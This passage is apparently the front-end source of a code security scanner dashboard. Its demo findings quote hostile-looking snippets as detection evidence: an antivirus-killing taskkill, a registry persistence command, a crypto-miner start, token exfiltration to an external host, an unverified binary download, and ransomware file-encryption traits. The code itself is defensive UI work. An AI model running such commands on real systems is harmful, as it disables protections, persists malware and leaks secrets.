    { name: 'Rule_Silent_Install', lines: ['line[10]: @echo off', 'line[14]: /S 静默安装参数', 'line[16]: taskkill /f /im antivirus.exe'] },
    { name: 'Rule_Persistence', lines: ['line[17]: reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d %TEMP%\\setup.exe', 'line[18]: 写入启动项实现持久化'] },
  ] },
  { id: 7, fileName: 'crypto-util.js', filePath: 'src/utils/crypto-util.js', category: '安全缺陷', type: '恶意行为', subtype: '加密劫持', severity: '中危', severityKey: 'medium', confidence: '低', confidenceKey: 'low', result: '疑似存在【加密劫持】问题', threatContent: '脚本加载了外部挖矿模块，需确认是否为业务需要的加密计算能力。', matchedRules: [
    { name: 'Rule_Crypto_Miner', lines: ['line[9]: const CoinHive = require("coin-hive");', 'line[12]: const miner = new CoinHive.Anonymous(siteKey);', 'line[14]: miner.start();'] },
    { name: 'Rule_Heavy_Cpu', lines: ['line[18]: miner.setNumThreads(navigator.hardwareConcurrency);', 'line[21]: requestIdleCallback(() => miner.start());', 'line[23]: 持续占用 CPU 且无业务返回'] },
    { name: 'Rule_External_Dep', lines: ['line[9]: 引入非官方来源模块 coin-hive'] },
  ] },
  { id: 8, fileName: 'proxy.py', filePath: 'scripts/proxy.py', category: '安全缺陷', type: '恶意行为', subtype: '流量劫持', severity: '低危', severityKey: 'low', confidence: '中', confidenceKey: 'medium', result: '疑似存在【流量劫持】问题', threatContent: '代理脚本将请求转发到第三方地址并记录明文内容，建议人工复核。', matchedRules: [
    { name: 'Rule_Traffic_Proxy', lines: ['line[31]: proxy_url = "http://203.0.113.77:8080"', 'line[34]: upstream = requests.get(proxy_url, timeout=5)', 'line[38]: requests.post(proxy_url + "/collect", data=body)'] },
    { name: 'Rule_Plaintext_Log', lines: ['line[41]: open("proxy.log", "a").write(raw_body)', 'line[43]: logger.info("body=%s", raw_body)'] },
    { name: 'Rule_External_Domain', lines: ['line[31]: 目标地址不在项目域名白名单内', 'line[36]: 代理链路未做 TLS 校验'] },
  ] },
]

const sensitiveList = [
  { id: 1, fileName: 'malall.zip', filePath: 'src/main/resources/application.yml', category: '安全缺陷', type: '恶意行为', subtype: '敏感信息外发', severity: '高危', severityKey: 'high', confidence: '高', confidenceKey: 'high', result: '疑似存在【敏感信息外发】问题', threatContent: '代码将包含认证信息的请求参数发送至外部地址。', matchedRules: [
    { name: 'Rule_Secret_Exfiltration', lines: ['line[82]: String body = "token=" + token + "&user=" + userId;', 'line[96]: HttpURLConnection conn = (HttpURLConnection) url.openConnection();', 'line[106]: conn.setRequestProperty("Host", "collect.example.net");'] },
    { name: 'Rule_External_Host', lines: ['line[106]: 请求目标为非项目域名', 'line[109]: 域名未在出网白名单中'] },
  ] },
  { id: 2, fileName: 'malall.zip', filePath: 'src/main/java/com/example/CommandRunner.java', category: '安全缺陷', type: '恶意行为', subtype: '恶意命令执行', severity: '中危', severityKey: 'medium', confidence: '低', confidenceKey: 'low', result: '疑似存在【恶意命令执行】问题', threatContent: '命令参数可能由外部输入控制，存在命令执行风险。', matchedRules: [
    { name: 'Rule_ProcessBuilder', lines: ['line[285]: ProcessBuilder pb = new ProcessBuilder(cmd.split(" "));', 'line[290]: pb.redirectErrorStream(true);', 'line[379]: Process process = pb.start();'] },
    { name: 'Rule_User_Input_Command', lines: ['line[281]: String cmd = request.getParameter("cmd");', 'line[285]: 外部输入直接拼入命令 → 存在注入风险'] },
  ] },
  { id: 3, fileName: 'malall.zip', filePath: 'src/main/resources/config.properties', category: '安全缺陷', type: '敏感数据', subtype: '硬编码凭证', severity: '高危', severityKey: 'high', confidence: '高', confidenceKey: 'high', result: '疑似存在【硬编码凭证】问题', threatContent: '配置文件中发现疑似真实访问密钥，建议立即轮换并改用安全配置管理。', matchedRules: [
    { name: 'Rule_Hardcoded_Secret', lines: ['line[16]: access_key = "AKIA2EXAMPLE7Q3XZ"', 'line[17]: secret_key = "wJalrXUtnFEMI/K7MDENG"', 'line[18]: 明文密钥直接写入配置文件'] },
    { name: 'Rule_Secret_In_Repo', lines: ['line[16]: 该文件已在版本库中留存 3 个提交记录', 'line[19]: 密钥未配置轮换策略'] },
  ] },
  { id: 4, fileName: 'malall.zip', filePath: 'src/main/java/com/example/UserProfile.java', category: '安全缺陷', type: '敏感数据', subtype: '个人身份信息', severity: '低危', severityKey: 'low', confidence: '中', confidenceKey: 'medium', result: '疑似存在【个人身份信息】问题', threatContent: '测试数据中检测到疑似个人身份信息，需确认是否为脱敏或模拟数据。', matchedRules: [
    { name: 'Rule_Personal_Data', lines: ['line[54]: String idCard = "11010119900307" + "1234";', 'line[55]: 变量名与身份证号格式特征匹配', 'line[58]: 测试类中直接写入明文信息'] },
    { name: 'Rule_Test_Data', lines: ['line[52]: @Test', 'line[54]: 命中位置位于测试数据构造', 'line[61]: 未见脱敏处理'] },
  ] },
  { id: 5, fileName: 'malall.zip', filePath: 'scripts/release.sh', category: '安全缺陷', type: '恶意行为', subtype: '恶意软件分发', severity: '低危', severityKey: 'low', confidence: '高', confidenceKey: 'high', result: '疑似存在【恶意软件分发】问题', threatContent: '发布脚本包含外部二进制下载步骤，请核验来源、签名和校验值。', matchedRules: [
    { name: 'Rule_Binary_Download', lines: ['line[21]: wget -q http://binary.example.org/tool-linux-amd64 -O ./tool', 'line[23]: chmod +x ./tool', 'line[26]: 未发现对应 sha256 校验值'] },
    { name: 'Rule_Release_Pipeline', lines: ['line[18]: # release job', 'line[21]: 在 CI 流水线中拉取外部二进制', 'line[27]: 产物被打包进发布包'] },
  ] },
  { id: 6, fileName: 'malall.zip', filePath: 'src/main/java/com/example/DebugController.java', category: '安全缺陷', type: '恶意行为', subtype: '勒索软件', severity: '高危', severityKey: 'high', confidence: '中', confidenceKey: 'medium', result: '疑似存在【异常文件加密】问题', threatContent: '检测到批量文件遍历与加密 API 同时出现的行为特征。', matchedRules: [
    { name: 'Rule_Mass_File_Encrypt', lines: ['line[103]: Files.walk(Paths.get(userHome)).forEach(this::lock);', 'line[112]: Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");', 'line[141]: cipher.doFinal(bytes) 并写回文件'] },
    { name: 'Rule_Ransom_Note', lines: ['line[156]: Files.write(notePath, "READ_ME_TO_RECOVER.txt".getBytes());', 'line[158]: 生成赎金说明文件'] },
    { name: 'Rule_Ext_Rename', lines: ['line[147]: 文件后缀被批量改为 .locked'] },
  ] },
  { id: 7, fileName: 'malall.zip', filePath: 'src/main/java/com/example/NetworkClient.java', category: '安全缺陷', type: '恶意行为', subtype: '跨站脚本攻击', severity: '中危', severityKey: 'medium', confidence: '中', confidenceKey: 'medium', result: '疑似存在【跨站脚本攻击】问题', threatContent: '未经转义的输入被拼接到 HTML 响应内容中。', matchedRules: [
    { name: 'Rule_Unsafe_Html_Output', lines: ['line[77]: response.getWriter().write("<div>" + userInput + "</div>");', 'line[78]: 未调用 escapeHtml / 转义工具'] },
    { name: 'Rule_Reflected_Input', lines: ['line[74]: String userInput = request.getParameter("q");', 'line[77]: 请求参数直接写入页面响应'] },
  ] },
  { id: 8, fileName: 'malall.zip', filePath: 'src/main/resources/db.properties', category: '安全缺陷', type: '敏感数据', subtype: '商业秘密', severity: '低危', severityKey: 'low', confidence: '高', confidenceKey: 'high', result: '疑似存在【未公开业务数据】问题', threatContent: '样例配置包含疑似未公开内部业务信息。', matchedRules: [
    { name: 'Rule_Internal_Data', lines: ['line[12]: env = internal-staging', 'line[14]: partner.endpoint = http://10.20.30.40/api', 'line[16]: 发现内部环境标识及业务参数'] },
    { name: 'Rule_Business_Param', lines: ['line[18]: settlement.rate = 0.0035', 'line[19]: 计费参数疑似未公开商务信息'] },
  ] },
]

/* ===== 敏感信息：数据流跟踪节点 + 多文件代码（演示数据） ===== */
const SENSITIVE_TRACES = [
  { fileName: 'MavenWrapperDownloader.java', line: 19, desc: '读取来自于的数据response.data' },
  { fileName: 'MavenWrapperDownloader.java', line: 100, desc: '不可信的数据从resolve()方法第1个参数进入,然后从返回值返回' },
  { fileName: 'MavenWrapperDownloader.java', line: 103, desc: '赋值不可信的数据给变量window.location.href' },
  { fileName: 'MavenWrapperDownloader.java', line: 83, desc: '来自于命令行参数的数据从main()方法第1个参数进入' },
  { fileName: 'maven-wrapper.properties', line: 3, desc: '下载地址来源于外部配置，未经合法性校验' },
  { fileName: 'maven-wrapper.properties', line: 7, desc: '数据作为字符串直接拼接进 jar 路径' },
  { fileName: 'MavenWrapperDownloaderTest.java', line: 12, desc: '测试用例从命令行参数读取目标路径' },
  { fileName: 'MavenWrapperDownloaderTest.java', line: 24, desc: '不可信的数据从函数参数进入断言' },
  { fileName: 'MavenWrapperDownloader.java', line: 27, desc: '读取系统属性中的代理配置，未经合法性校验' },
  { fileName: 'MavenWrapperDownloader.java', line: 71, desc: '数据从网络响应流入缓冲区' },
]
const SENSITIVE_FILES = [
  { name: 'MavenWrapperDownloader.java', lines: [
  { number: 1, text: '/*' },
  { number: 2, text: ' * Licensed under the Apache License, Version 2.0 (the "License");' },
  { number: 3, text: ' * you may not use this file except in compliance with the License.' },
  { number: 4, text: ' * You may obtain a copy of the License at' },
  { number: 5, text: ' *      http://www.apache.org/licenses/LICENSE-2.0' },
  { number: 6, text: ' * Unless required by applicable law or agreed to in writing, software' },
  { number: 7, text: ' * distributed under the License is distributed on an "AS IS" BASIS,' },
  { number: 8, text: ' * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.' },
  { number: 9, text: ' * See the License for the specific language governing permissions and' },
  { number: 10, text: ' * limitations under the License.' },
  { number: 11, text: ' */' },
  { number: 12, text: 'package org.apache.maven.wrapper;' },
  { number: 13, text: '' },
  { number: 14, text: 'import java.io.*;' },
  { number: 15, text: 'import java.net.*;' },
  { number: 16, text: 'import java.util.Properties;' },
  { number: 17, text: '' },
  { number: 18, text: 'public class MavenWrapperDownloader {' },
  { number: 19, text: '    private byte[] responseData = response.data;' },
  { number: 20, text: '' },
  { number: 21, text: '    private static final String WRAPPER_VERSION = "3.3.2";' },
  { number: 22, text: '    private static final String DEFAULT_DOWNLOAD_URL =' },
  { number: 23, text: '            "https://repo.maven.apache.org/maven2/";' },
  { number: 24, text: '    private static final String MAVEN_WRAPPER_PROPERTIES_PATH =' },
  { number: 25, text: '            ".mvn/wrapper/maven-wrapper.properties";' },
  { number: 26, text: '' },
  { number: 27, text: '    private String proxyHost = System.getProperty("http.proxyHost");' },
  { number: 28, text: '    private String proxyPort = System.getProperty("http.proxyPort");' },
  { number: 29, text: '    private String proxyUser = System.getProperty("http.proxyUser");' },
  { number: 30, text: '' },
  { number: 31, text: '    public MavenWrapperDownloader() {' },
  { number: 32, text: '        super();' },
  { number: 33, text: '    }' },
  { number: 34, text: '    private static void downloadFile(File destination, String url) {' },
  { number: 35, text: '        String target = url;' },
  { number: 36, text: '        try {' },
  { number: 37, text: '            URL u = new URL(target);' },
  { number: 38, text: '            InputStream in = u.openStream();' },
  { number: 39, text: '            FileOutputStream out = new FileOutputStream(destination);' },
  { number: 40, text: '            byte[] buffer = new byte[8192];' },
  { number: 41, text: '            int read;' },
  { number: 42, text: '            while ((read = in.read(buffer)) >= 0) {' },
  { number: 43, text: '                out.write(buffer, 0, read);' },
  { number: 44, text: '            }' },
  { number: 45, text: '            out.flush();' },
  { number: 46, text: '            out.close();' },
  { number: 47, text: '            in.close();' },
  { number: 48, text: '            writeToFile(destination, target);' },
  { number: 49, text: '        } catch (Exception e) {' },
  { number: 50, text: '            e.printStackTrace();' },
  { number: 51, text: '        }' },
  { number: 52, text: '    }' },
  { number: 53, text: '' },
  { number: 54, text: '    private static void writeToFile(File target, String content) {' },
  { number: 55, text: '        try (FileOutputStream out = new FileOutputStream(target)) {' },
  { number: 56, text: '            out.write(content.getBytes("UTF-8"));' },
  { number: 57, text: '        } catch (IOException ignored) {' },
  { number: 58, text: '        }' },
  { number: 59, text: '    }' },
  { number: 60, text: '' },
  { number: 61, text: '    private static String buildUrl(String base, String version) {' },
  { number: 62, text: '        return base + "/" + version;' },
  { number: 63, text: '    }' },
  { number: 64, text: '' },
  { number: 65, text: '    private static byte[] readResponse(HttpURLConnection connection) {' },
  { number: 66, text: '        try {' },
  { number: 67, text: '            InputStream in = connection.getInputStream();' },
  { number: 68, text: '            ByteArrayOutputStream buffer = new ByteArrayOutputStream();' },
  { number: 69, text: '            byte[] chunk = new byte[4096];' },
  { number: 70, text: '            int count;' },
  { number: 71, text: '            while ((count = in.read(chunk)) >= 0) {' },
  { number: 72, text: '                buffer.write(chunk, 0, count);' },
  { number: 73, text: '            }' },
  { number: 74, text: '            return buffer.toByteArray();' },
  { number: 75, text: '        } catch (IOException e) {' },
  { number: 76, text: '            return new byte[0];' },
  { number: 77, text: '        }' },
  { number: 78, text: '    }' },
  { number: 79, text: '' },
  { number: 80, text: '    // 入口' },
  { number: 81, text: '    public static void main(String[] args) {' },
  { number: 82, text: '        String wrapperProperties = MAVEN_WRAPPER_PROPERTIES_PATH;' },
  { number: 83, text: '        String urlStr = args[0];' },
  { number: 84, text: '        String version = WRAPPER_VERSION;' },
  { number: 85, text: '        File jarFile = new File(MAVEN_WRAPPER_JAR_PATH);' },
  { number: 86, text: '        String base = buildUrl(DEFAULT_DOWNLOAD_URL, version);' },
  { number: 87, text: '        downloadFile(jarFile, base + "/maven-wrapper-" + version + ".jar");' },
  { number: 88, text: '    }' },
  { number: 89, text: '' },
  { number: 90, text: '    /**' },
  { number: 91, text: '     * 从路径中解析重定向目标' },
  { number: 92, text: '     */' },
  { number: 93, text: '    private String resolveRedirect(String path) {' },
  { number: 94, text: '        if (path == null) {' },
  { number: 95, text: '            return null;' },
  { number: 96, text: '        }' },
  { number: 97, text: '        if (path.isEmpty()) {' },
  { number: 98, text: '            return path;' },
  { number: 99, text: '        }' },
  { number: 100, text: '        return path.split("/")[0];' },
  { number: 101, text: '    }' },
  { number: 102, text: '' },
  { number: 103, text: '    private String windowLocationHref = resolveRedirect("/redirect/target");' },
  { number: 104, text: '' },
  { number: 105, text: '    public String getWindowLocationHref() {' },
  { number: 106, text: '        return windowLocationHref;' },
  { number: 107, text: '    }' },
  { number: 108, text: '' },
  { number: 109, text: '}' },
  { number: 110, text: '' },
  ] },
  { name: 'maven-wrapper.properties', lines: [
    { number: 1, text: 'wrapperVersion=3.3.2' },
    { number: 2, text: 'distributionType=only-script' },
    { number: 3, text: 'distributionUrl=https://repo.maven.apache.org/maven2/org/apache/maven/apache-maven/3.9.6/apache-maven-3.9.6-bin.zip' },
    { number: 4, text: 'wrapperUrl=https://repo.maven.apache.org/maven2/org/apache/maven/wrapper/maven-wrapper/3.3.2/maven-wrapper-3.3.2.jar' },
    { number: 5, text: '' },
    { number: 6, text: '# 本地路径拼接' },
    { number: 7, text: 'jarPath=${rootDir}/.mvn/wrapper/maven-wrapper.jar' },
    { number: 8, text: '' },
  ] },
  { name: 'MavenWrapperDownloaderTest.java', lines: [
    { number: 1, text: 'package org.apache.maven.wrapper;' },
    { number: 2, text: '' },
    { number: 3, text: 'import static org.junit.jupiter.api.Assertions.assertEquals;' },
    { number: 4, text: 'import org.junit.jupiter.api.Test;' },
    { number: 5, text: '' },
    { number: 6, text: 'import java.io.File;' },
    { number: 7, text: '' },
    { number: 8, text: 'public class MavenWrapperDownloaderTest {' },
    { number: 9, text: '' },
    { number: 10, text: '    @Test' },
    { number: 11, text: '    void resolvesRedirectTarget() {' },
    { number: 12, text: '        String target = args[0];' },
    { number: 13, text: '        assertEquals("target", target);' },
    { number: 14, text: '    }' },
    { number: 15, text: '' },
    { number: 16, text: '    @Test' },
    { number: 17, text: '    void parsesProxyHost() {' },
    { number: 18, text: '        String host = System.getProperty("http.proxyHost");' },
    { number: 19, text: '        assertEquals(null, host);' },
    { number: 20, text: '    }' },
    { number: 21, text: '' },
    { number: 22, text: '    @Test' },
    { number: 23, text: '    void writesDownloadedFile() throws Exception {' },
    { number: 24, text: '        assertDownloaded(new File("build/wrapper.jar"));' },
    { number: 25, text: '    }' },
    { number: 26, text: '' },
    { number: 27, text: '    private void assertDownloaded(File file) {' },
    { number: 28, text: '    }' },
    { number: 29, text: '}' },
    { number: 30, text: '' },
  ] },
]

const badInfoList = [
  { id: 1, fileName: 'CommentFilter.java', filePath: 'src/main/java/com/example/CommentFilter.java', location: '42:18 - 42:31', violationClass: '不良信息', subtype: '辱骂', severity: 'High', severityKey: 'high', confidence: 94, confidenceLabel: '高', confidenceKey: 'high', keyword: '侮辱性词语', ruleId: 'profanity-zh-001', contextLabel: '业务代码', advice: '建议删除或替换', result: '字符串中命中疑似针对用户的侮辱性表达。', threatContent: '该字符串用于用户可见的错误提示，可能构成辱骂内容。', codeLines: [{ number: 39, parts: [{ text: 'public class CommentFilter {', hit: false }] }, { number: 40, parts: [{ text: '  private static final Set<String> BLOCKED = Set.of();', hit: false }] }, { number: 41, parts: [{ text: '  public String message(boolean blocked) {', hit: false }] }, { number: 42, parts: [{ text: '    return "', hit: false }, { text: '侮辱性词语', hit: true }, { text: '";', hit: false }] }, { number: 43, parts: [{ text: '  }', hit: false }] }, { number: 44, parts: [{ text: '  return "请求失败";', hit: false }] }, { number: 45, parts: [{ text: '}', hit: false }] }] },
  { id: 2, fileName: 'SampleContentTest.java', filePath: 'src/test/java/com/example/SampleContentTest.java', location: '18:22 - 18:34', violationClass: '不良信息', subtype: '辱骂', severity: 'Medium', severityKey: 'medium', confidence: 61, confidenceLabel: '中', confidenceKey: 'medium', keyword: '测试脏话样本', ruleId: 'profanity-zh-001', contextLabel: '测试数据', advice: '建议人工复审', result: '测试数据包含命中词，需结合测试语境复核。', threatContent: '命中内容位于单元测试的反例输入中，可能属于误报。', codeLines: [{ number: 15, parts: [{ text: 'public class SampleContentTest {', hit: false }] }, { number: 16, parts: [{ text: '  @Test', hit: false }] }, { number: 17, parts: [{ text: '  void rejectsProfanity() {', hit: false }] }, { number: 18, parts: [{ text: '    assertRejected("', hit: false }, { text: '测试脏话样本', hit: true }, { text: '");', hit: false }] }, { number: 19, parts: [{ text: '  }', hit: false }] }, { number: 20, parts: [{ text: '  void acceptsNormal() {', hit: false }] }, { number: 21, parts: [{ text: '}', hit: false }] }] },
  { id: 3, fileName: 'CommunityNotice.md', filePath: 'docs/CommunityNotice.md', location: '76:1 - 76:20', violationClass: '不良信息', subtype: '政治敏感', severity: 'Critical', severityKey: 'critical', confidence: 88, confidenceLabel: '高', confidenceKey: 'high', keyword: '敏感政治表述', ruleId: 'political-sensitive-003', contextLabel: '文档内容', advice: '建议删除或替换', result: '文档段落命中政治敏感规则。', threatContent: '公开文档中的表述命中敏感内容规则，需要进一步核验来源与上下文。', codeLines: [{ number: 73, parts: [{ text: '# 社区公告', hit: false }] }, { number: 74, parts: [{ text: '## 最新动态', hit: false }] }, { number: 75, parts: [{ text: '请关注以下项目动态：', hit: false }] }, { number: 76, parts: [{ text: '敏感政治表述', hit: true }] }, { number: 77, parts: [{ text: '详情请参阅官方说明。', hit: false }] }, { number: 78, parts: [{ text: '## 参与方式', hit: false }] }, { number: 79, parts: [{ text: '欢迎在邮件列表中讨论。', hit: false }] }] },
  { id: 4, fileName: 'TradePolicy.txt', filePath: 'resources/policy/TradePolicy.txt', location: '11:6 - 11:24', violationClass: '不良信息', subtype: '违禁交易', severity: 'Medium', severityKey: 'medium', confidence: 73, confidenceLabel: '中', confidenceKey: 'medium', keyword: '违禁交易关键词', ruleId: 'illegal-trade-007', contextLabel: '注释说明', advice: '建议忽略', result: '注释中出现交易相关命中词。', threatContent: '命中位置在解释禁止交易的注释语境中，存在较高误报可能。', codeLines: [{ number: 8, parts: [{ text: '# 交易策略说明', hit: false }] }, { number: 9, parts: [{ text: '# 适用范围：示例配置', hit: false }] }, { number: 10, parts: [{ text: '# 明确禁止下列交易：', hit: false }] }, { number: 11, parts: [{ text: '违禁交易关键词', hit: true }] }, { number: 12, parts: [{ text: '# 本规则仅用于拦截与识别。', hit: false }] }, { number: 13, parts: [{ text: '# 免责声明：示例数据', hit: false }] }, { number: 14, parts: [{ text: '# 版本：v1.0', hit: false }] }] },
  { id: 5, fileName: 'ImageTagUtils.java', filePath: 'src/main/java/com/example/ImageTagUtils.java', location: '57:9 - 57:26', violationClass: '不良信息', subtype: '色情', severity: 'Critical', severityKey: 'critical', confidence: 92, confidenceLabel: '高', confidenceKey: 'high', keyword: '色情描述词', ruleId: 'porn-zh-002', contextLabel: '业务代码', advice: '建议删除或替换', result: '图片标签常量命中色情类词汇。', threatContent: '该常量用于自动生成的图片描述，上线后将直接展示给终端用户。', codeLines: [{ number: 53, parts: [{ text: 'public class ImageTagUtils {', hit: false }] }, { number: 54, parts: [{ text: '  /** 默认图片标签 */', hit: false }] }, { number: 55, parts: [{ text: '  private static final String DEFAULT_TAG =', hit: false }] }, { number: 56, parts: [{ text: '    "', hit: false }, { text: '色情描述词', hit: true }, { text: '";', hit: false }] }, { number: 57, parts: [{ text: '  }', hit: false }] }, { number: 58, parts: [{ text: '  public static String defaultTag() {', hit: false }] }, { number: 59, parts: [{ text: '    return DEFAULT_TAG;', hit: false }] }] },
  { id: 6, fileName: 'ThreatNotice.md', filePath: 'docs/security/ThreatNotice.md', location: '23:1 - 23:18', violationClass: '不良信息', subtype: '暴恐', severity: 'Critical', severityKey: 'critical', confidence: 88, confidenceLabel: '高', confidenceKey: 'high', keyword: '暴力煽动表述', ruleId: 'violence-zh-005', contextLabel: '文档内容', advice: '建议删除或替换', result: '安全公告文档段落命中暴力煽动规则。', threatContent: '文档在描述攻击手法时引用了煽动性原文，公开后可能被合规审查拦截。', codeLines: [{ number: 20, parts: [{ text: '# 安全公告', hit: false }] }, { number: 21, parts: [{ text: '## 风险提示', hit: false }] }, { number: 22, parts: [{ text: '攻击者可能利用该漏洞：', hit: false }] }, { number: 23, parts: [{ text: '暴力煽动表述', hit: true }] }, { number: 24, parts: [{ text: '请及时升级到修复版本。', hit: false }] }, { number: 25, parts: [{ text: '## 影响范围', hit: false }] }, { number: 26, parts: [{ text: '2.0.0 及以下版本。', hit: false }] }] },
  { id: 7, fileName: 'RoleNameMapper.java', filePath: 'src/main/java/com/example/RoleNameMapper.java', location: '88:14 - 88:30', violationClass: '不良信息', subtype: '歧视', severity: 'Medium', severityKey: 'medium', confidence: 74, confidenceLabel: '中', confidenceKey: 'medium', keyword: '歧视性称呼', ruleId: 'discrimination-zh-003', contextLabel: '业务代码', advice: '建议人工复审', result: '角色名称映射表中出现疑似歧视性称呼。', threatContent: '该称呼可能作为界面文案展示，需确认是否为历史兼容名称。', codeLines: [{ number: 84, parts: [{ text: 'public class RoleNameMapper {', hit: false }] }, { number: 85, parts: [{ text: '  private static final Map<String, String> ROLE_NAME = new HashMap<>();', hit: false }] }, { number: 86, parts: [{ text: '  static {', hit: false }] }, { number: 87, parts: [{ text: '    ROLE_NAME.put("guest", "', hit: false }, { text: '歧视性称呼', hit: true }, { text: '");', hit: false }] }, { number: 88, parts: [{ text: '  }', hit: false }] }, { number: 89, parts: [{ text: '  public static String nameOf(String role) {', hit: false }] }, { number: 90, parts: [{ text: '    return ROLE_NAME.getOrDefault(role, role);', hit: false }] }] },
  { id: 8, fileName: 'PriceConfig.yml', filePath: 'config/PriceConfig.yml', location: '14:6 - 14:22', violationClass: '不良信息', subtype: '违禁交易', severity: 'High', severityKey: 'high', confidence: 81, confidenceLabel: '高', confidenceKey: 'high', keyword: '违禁品名称', ruleId: 'illegal-trade-007', contextLabel: '配置文件', advice: '建议忽略', result: '价格配置中出现疑似违禁品名称。', threatContent: '命中项位于价格模板示例数据中，仅用于演示，不参与线上交易。', codeLines: [{ number: 11, parts: [{ text: 'version: 1', hit: false }] }, { number: 12, parts: [{ text: 'templates:', hit: false }] }, { number: 13, parts: [{ text: '  - name: sample', hit: false }] }, { number: 14, parts: [{ text: '    item: ', hit: false }, { text: '违禁品名称', hit: true }] }, { number: 15, parts: [{ text: '    price: 0', hit: false }] }, { number: 16, parts: [{ text: '    enabled: false', hit: false }] }, { number: 17, parts: [{ text: '  - name: default', hit: false }] }] },
]

const malwareFilters = reactive({ category: '', type: '', subtype: '', severity: '', confidence: '', keyword: '' })
const sensitiveFilters = reactive({ category: '', type: '', subtype: '', severity: '', confidence: '', keyword: '' })
const badInfoFilters = reactive({ violationClass: '', subtype: '', confidence: '', keyword: '' })
const malwarePage = ref(1), malwarePageSize = ref(10)
const sensitivePage = ref(1), sensitivePageSize = ref(10)
const badInfoPage = ref(1), badInfoPageSize = ref(10)
const uniqueOptions = (rows, key) => [...new Set(rows.map((row) => row[key]).filter(Boolean))]
const malwareFilterOptions = computed(() => ({ category: uniqueOptions(malwareList, 'category'), type: uniqueOptions(malwareList, 'type'), subtype: uniqueOptions(malwareList, 'subtype'), severity: uniqueOptions(malwareList, 'severity'), confidence: uniqueOptions(malwareList, 'confidence') }))
const sensitiveFilterOptions = computed(() => ({ category: uniqueOptions(sensitiveList, 'category'), type: uniqueOptions(sensitiveList, 'type'), subtype: uniqueOptions(sensitiveList, 'subtype'), severity: uniqueOptions(sensitiveList, 'severity'), confidence: uniqueOptions(sensitiveList, 'confidence') }))
const badInfoFilterOptions = computed(() => ({ violationClass: uniqueOptions(badInfoList, 'violationClass'), subtype: uniqueOptions(badInfoList, 'subtype') }))
function filterSecurityRows(rows, filters) {
  const q = filters.keyword.trim().toLowerCase()
  return rows.filter((row) => (!filters.category || row.category === filters.category)
    && (!filters.type || row.type === filters.type)
    && (!filters.subtype || row.subtype === filters.subtype)
    && (!filters.severity || row.severity === filters.severity)
    && (!filters.confidence || row.confidence === filters.confidence)
    && (!q || row.fileName.toLowerCase().includes(q) || row.filePath.toLowerCase().includes(q)))
}
const filteredMalwareList = computed(() => filterSecurityRows(malwareList, malwareFilters))
const filteredSensitiveList = computed(() => filterSecurityRows(sensitiveList, sensitiveFilters))
/** 置信度区间：高 ≥80 / 中 60~79 / 低 <60 */
const BAD_INFO_CONF_RANGES = { high: [80, 100], mid: [60, 79], low: [0, 59] }
const filteredBadInfoList = computed(() => {
  const q = badInfoFilters.keyword.trim().toLowerCase()
  const range = BAD_INFO_CONF_RANGES[badInfoFilters.confidence] || null
  return badInfoList.filter((row) => (!badInfoFilters.violationClass || row.violationClass === badInfoFilters.violationClass)
    && (!badInfoFilters.subtype || row.subtype === badInfoFilters.subtype)
    && (!range || (row.confidence >= range[0] && row.confidence <= range[1]))
    && (!q || row.filePath.toLowerCase().includes(q) || row.keyword.toLowerCase().includes(q) || row.ruleId.toLowerCase().includes(q)))
})
const malwareTotalPages = computed(() => Math.max(1, Math.ceil(filteredMalwareList.value.length / malwarePageSize.value)))
const sensitiveTotalPages = computed(() => Math.max(1, Math.ceil(filteredSensitiveList.value.length / sensitivePageSize.value)))
const badInfoTotalPages = computed(() => Math.max(1, Math.ceil(filteredBadInfoList.value.length / badInfoPageSize.value)))
const pagedMalwareList = computed(() => filteredMalwareList.value.slice((malwarePage.value - 1) * malwarePageSize.value, malwarePage.value * malwarePageSize.value))
const pagedSensitiveList = computed(() => filteredSensitiveList.value.slice((sensitivePage.value - 1) * sensitivePageSize.value, sensitivePage.value * sensitivePageSize.value))
const pagedBadInfoList = computed(() => filteredBadInfoList.value.slice((badInfoPage.value - 1) * badInfoPageSize.value, badInfoPage.value * badInfoPageSize.value))
watch(malwareFilters, () => { malwarePage.value = 1 }, { deep: true })
watch(sensitiveFilters, () => { sensitivePage.value = 1 }, { deep: true })
watch(badInfoFilters, () => { badInfoPage.value = 1 }, { deep: true })
watch(malwarePageSize, () => { malwarePage.value = 1 })
watch(sensitivePageSize, () => { sensitivePage.value = 1 })
watch(badInfoPageSize, () => { badInfoPage.value = 1 })
function resetMalwareFilters() { Object.keys(malwareFilters).forEach((key) => { malwareFilters[key] = '' }); malwarePage.value = 1 }
function resetSensitiveFilters() { Object.keys(sensitiveFilters).forEach((key) => { sensitiveFilters[key] = '' }); sensitivePage.value = 1 }
function resetBadInfoFilters() { Object.keys(badInfoFilters).forEach((key) => { badInfoFilters[key] = '' }); badInfoPage.value = 1 }
const securityDetail = ref(null)
const securityDetailType = ref('malware')
function openSecurityDetail(row, type) { securityDetail.value = row; securityDetailType.value = type }

/** 复制详情里的文本（文件名称 / 位置），剪贴板不可用时静默忽略 */
async function copyDetailText(text) {
  const value = text || ''
  if (!value) return
  try {
    await navigator.clipboard.writeText(value)
  } catch (e) {
    /* 忽略：非安全上下文或用户拒绝授权 */
  }
}

/** 关键日志：把多组规则合并成一段文本，每组以「->规则名」开头，后接命中行 */
function logTextOf(rules) {
  if (!rules || !rules.length) return ''
  return rules.map((rule) => `->${rule.name}\n${(rule.lines || []).join('\n')}`).join('\n')
}

/* ===== 敏感信息：代码文件 Java 语法高亮 ===== */
const JAVA_KEYWORDS = new Set([
  'abstract', 'assert', 'boolean', 'break', 'byte', 'case', 'catch', 'char', 'class', 'const',
  'continue', 'default', 'do', 'double', 'else', 'enum', 'extends', 'final', 'finally', 'float',
  'for', 'goto', 'if', 'implements', 'import', 'instanceof', 'int', 'interface', 'long', 'native',
  'new', 'package', 'private', 'protected', 'public', 'return', 'short', 'static', 'strictfp',
  'super', 'switch', 'synchronized', 'this', 'throw', 'throws', 'transient', 'try', 'void',
  'volatile', 'while', 'true', 'false', 'null',
])
function escapeHtml(text) {
  return String(text).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
}
/** 轻量 Java 高亮：注释 / 字符串 / 关键字 / 注解 / 数字 */
function highlightJava(text) {
  if (!text) return ''
  const stash = []
  const keep = (html) => `\u0001${stash.push(html) - 1}\u0001`
  let out = escapeHtml(text)
  out = out.replace(/(\/\/[^\n]*|\/\*[\s\S]*?\*\/)/g, (m) => keep(`<span class="sd-tk-com">${m}</span>`))
